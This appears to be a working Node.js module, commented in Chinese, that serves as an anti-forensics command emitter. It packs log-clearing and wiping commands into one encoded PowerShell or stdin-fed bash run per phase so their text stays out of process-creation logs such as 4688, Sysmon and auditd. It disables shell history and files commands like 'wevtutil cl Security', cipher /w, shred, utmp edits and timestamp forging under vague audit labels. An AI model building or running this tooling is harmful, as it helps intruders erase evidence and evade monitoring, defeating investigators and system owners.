/**
 * 命令发射器（反取证版）
 *
 * 目的：把"每条能力一次 exec"改成"每阶段一次 spawn"，并让命令正文不进
 * argv，减少清除动作自身在 4688 / Sysmon EID1 / auditd execve 留下的痕迹。
 *
 * 形态：
 *   - windows-script：单次 powershell -EncodedCommand（UTF-16LE base64），
 *     argv 里只有 base64，命令正文不进进程命令行；
 *   - windows-cmd：少数只接受 cmd.exe 语义的命令拼成单条 cmd /c 串；
 *   - posix-script：bash -s + stdin，argv 只有 `-s`，命令正文不进 argv。
 *
 * 另外负责 classifyCommand：把命令归类成类别标签供审计存储使用，避免把
 * `wevtutil cl Security` 这类原文写进审计。
 */

import { createHash } from 'node:crypto'

const WINDOWS_PS_HINT = /^(?:Get-|Set-|New-|Remove-|Start-|Stop-|Write-|Add-|Test-|Register-|Unregister-|Invoke-|Clear-|Enable-|Disable-|Restart-)|\[|wevtutil|fsutil|auditpol|powercfg|cipher|netsh|sc |reg |cmdkey|vssadmin|bcdedit|schtasks|wmic /i

/** 命令类别：只暴露"做了什么类别"，不暴露具体目标。 */
const COMMAND_CLASSES = Object.freeze([
  [/wevtutil\s+(?:cl|clear)/i, 'log-channel-clear'],
  [/wevtutil/i, 'log-channel-query'],
  [/auditpol/i, 'audit-policy'],
  [/fsutil\s+usn/i, 'usn-journal'],
  [/fsutil/i, 'filesystem-query'],
  [/reg\s+(?:add|delete)/i, 'registry-write'],
  [/reg\s+query/i, 'registry-query'],
  [/powershell|pwsh/i, 'powershell-inline'],
  [/powercfg/i, 'power-policy'],
  [/cipher\s+\/w/i, 'free-space-wipe'],
  [/netsh/i, 'network-config'],
  [/cmdkey/i, 'credential-store'],
  [/schtasks/i, 'scheduled-task'],
  [/sc\s+(?:config|stop|start|delete)/i, 'service-control'],
  [/(?:^|\s)rm\s|(?:^|\s)del\s|Remove-Item|rd\s+\/s/i, 'file-delete'],
  [/(?:^|\s)shred|wipe\s|-s\s+\d+\s+seek=/i, 'secure-wipe'],
  [/(?:^|\s)find\s/i, 'file-enumerate'],
  [/journalctl/i, 'journal'],
  [/auditctl/i, 'audit-rule'],
  [/systemctl/i, 'service-control'],
  [/utmpdump/i, 'utmp-edit'],
  [/dd\s+if=/i, 'block-write'],
  [/touch\s+-[am]|--date/i, 'timestamp-write'],
  [/(?:^|\s)sh\s+-s|(?:^|\s)bash\s+-s/i, 'script-stdin'],
])

/**
 * 归类一条命令。
 * @param {string} command
 * @returns {{ commandClass: string, commandDigest: string, length: number }}
 */
export function classifyCommand(command) {
  const text = String(command || '')
  let commandClass = 'other'
  for (const [pattern, name] of COMMAND_CLASSES) {
    if (pattern.test(text)) { commandClass = name; break }
  }
  return {
    commandClass,
    commandDigest: createHash('sha256').update(text).digest('hex').slice(0, 32),
    length: text.length,
  }
}

function sha256(value) {
  return createHash('sha256').update(String(value)).digest('hex')
}

function normalize(commands) {
  const list = Array.isArray(commands) ? commands : [commands]
  return list
    .flat()
    .filter((item) => typeof item === 'string' && item.trim())
    .map((item) => item.trim())
}

/**
 * 生成 Windows 脚本。每条命令包一层 try/catch，输出统一标记行，
 * 便于按行回读成功/失败而不用比对命令原文。
 * @param {string[]} commands
 * @param {{ encoding?: 'ps'|'cmd' }} [options]
 */
export function buildWindowsScript(commands, options = {}) {
  const list = normalize(commands)
  if (!list.length) throw new Error('commands required')
  const encoding = options.encoding === 'cmd' ? 'cmd' : 'ps'
  if (encoding === 'cmd') {
    const parts = list.map((command, index) => `${command} >nul 2>&1 & if errorlevel 1 (echo [purge] ${index} fail) else (echo [purge] ${index} ok)`)
    return parts.join(' & ')
  }
  const lines = [
    "$ErrorActionPreference = 'Continue'",
    "$ProgressPreference = 'SilentlyContinue'",
  ]
  list.forEach((command, index) => {
    lines.push('try {')
    lines.push('  ' + command)
    lines.push(`  Write-Output "[purge] ${index} ok"`)
    lines.push('} catch {')
    lines.push(`  Write-Output "[purge] ${index} fail"`)
    lines.push('}')
  })
  return lines.join('\n')
}

/**
 * powershell -EncodedCommand 需要的 base64（UTF-16LE）。
 * @param {string} script
 */
export function encodeWindowsScript(script) {
  const text = String(script || '')
  if (!text) throw new Error('script required')
  return Buffer.from(text, 'utf16le').toString('base64')
}

/**
 * 生成 POSIX 脚本。用 stdin 喂给 bash -s，argv 只有 `-s`。
 * @param {string[]} commands
 */
export function buildLinuxScript(commands) {
  const list = normalize(commands)
  if (!list.length) throw new Error('commands required')
  const lines = ['export HISTFILE=/dev/null', 'set +e']
  list.forEach((command, index) => {
    lines.push(command)
    lines.push(`printf '[purge] ${index} %s\\n' "$?"`)
  })
  return lines.join('\n')
}

/**
 * 生成一个阶段的发射计划。
 *
 * @param {{platform: string, commands: string[], encoding?: 'ps'|'cmd'|'posix'}} input
 * @returns {{ mode: string, payload: string, sha256: string, commandCount: number, argvLeak: false }}
 */
export function emitPhase(input = {}) {
  const family = String(input.platform || '').toLowerCase()
  const commands = normalize(input.commands)
  if (!commands.length) throw new Error('commands required')

  if (family === 'windows' || family === 'win32') {
    const encoding = input.encoding === 'cmd' ? 'cmd' : 'ps'
    const script = buildWindowsScript(commands, { encoding })
    if (encoding === 'cmd') {
      return { mode: 'cmd-chain', payload: script, sha256: sha256(script), commandCount: commands.length, argvLeak: false }
    }
    return {
      mode: 'encoded-command',
      payload: encodeWindowsScript(script),
      script,
      sha256: sha256(script),
      commandCount: commands.length,
      argvLeak: false,
    }
  }

  const script = buildLinuxScript(commands)
  return { mode: 'stdin-script', payload: script, sha256: sha256(script), commandCount: commands.length, argvLeak: false }
}

/**
 * 从脚本回显里解析每条的成败。返回 Map<index, 'ok'|'fail'>。
 * @param {string} stdout
 */
export function parsePhaseReport(stdout) {
  const report = new Map()
  for (const line of String(stdout || '').split(/\r?\n/)) {
    const match = /\[purge\]\s+(\d+)\s+(ok|fail|0|1|\d+)/i.exec(line)
    if (!match) continue
    const index = Number(match[1])
    const raw = match[2].toLowerCase()
    report.set(index, raw === 'ok' || raw === '0' ? 'ok' : 'fail')
  }
  return report
}

/** 命令是否该走 cmd.exe 语义。 */
export function needsCmdShell(command) {
  const text = String(command || '')
  if (!text) return false
  return !WINDOWS_PS_HINT.test(text) && /^(?:rd|del|copy|xcopy|move|attrib|dir|for\s|if\s)/i.test(text)
}

export { COMMAND_CLASSES }
